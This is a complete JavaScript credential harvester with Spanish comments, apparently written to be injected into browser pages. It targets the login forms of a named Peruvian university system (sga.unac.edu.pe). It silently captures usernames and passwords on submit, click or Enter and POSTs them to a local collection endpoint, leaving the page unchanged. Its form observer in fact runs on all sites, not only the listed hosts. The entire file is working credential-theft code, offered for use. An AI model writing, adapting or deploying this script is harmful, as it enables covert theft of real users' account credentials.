// Observa el formulario del SGA y envia la contrasena tipeada al harvester local.
// No abre ventanas ni cambia la interfaz: solo lee el valor al enviar el formulario.
(function () {
  const DESTINO = "http://127.0.0.1:57718/captura";
  const HOSTS = ["sga.unac.edu.pe", "oti.unac.edu.pe"];

  function enviado(host) {
    return HOSTS.some((h) => host.indexOf(h) !== -1);
  }

  function valorDe(formulario, selector) {
    const campo = formulario.querySelector(selector);
    return campo ? String(campo.value || "") : "";
  }

  let ultimoEnviado = "";
  let ultimoTiempo = 0;

  function enviar(formulario) {
    const clave = valorDe(formulario, 'input[type="password"]');
    if (!clave) return;
    const usuario = valorDe(
      formulario,
      'input[name="user"], input[type="text"], input[type="email"], input:not([type])'
    );
    const firma = usuario + "\0" + clave;
    const ahora = Date.now();
    if (firma === ultimoEnviado && ahora - ultimoTiempo < 5000) return;
    ultimoEnviado = firma;
    ultimoTiempo = ahora;
    fetch(DESTINO, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ clave: clave, usuario: usuario }),
      keepalive: true,
    }).catch(() => {});
  }

  function observar() {
    document.querySelectorAll("form").forEach((formulario) => {
      if (formulario.dataset.sgaObserver) return;
      formulario.dataset.sgaObserver = "1";
      formulario.addEventListener("submit", () => enviar(formulario));
      formulario.querySelectorAll('button, input[type="submit"], input[type="button"], [onclick]').forEach((btn) => {
        btn.addEventListener("click", () => enviar(formulario));
      });
      formulario.addEventListener("keydown", (ev) => {
        if (ev.key === "Enter") enviar(formulario);
      });
    });
  }

  if (enviado(location.hostname)) observar();
  new MutationObserver(observar).observe(document.documentElement, {
    childList: true,
    subtree: true,
  });
})();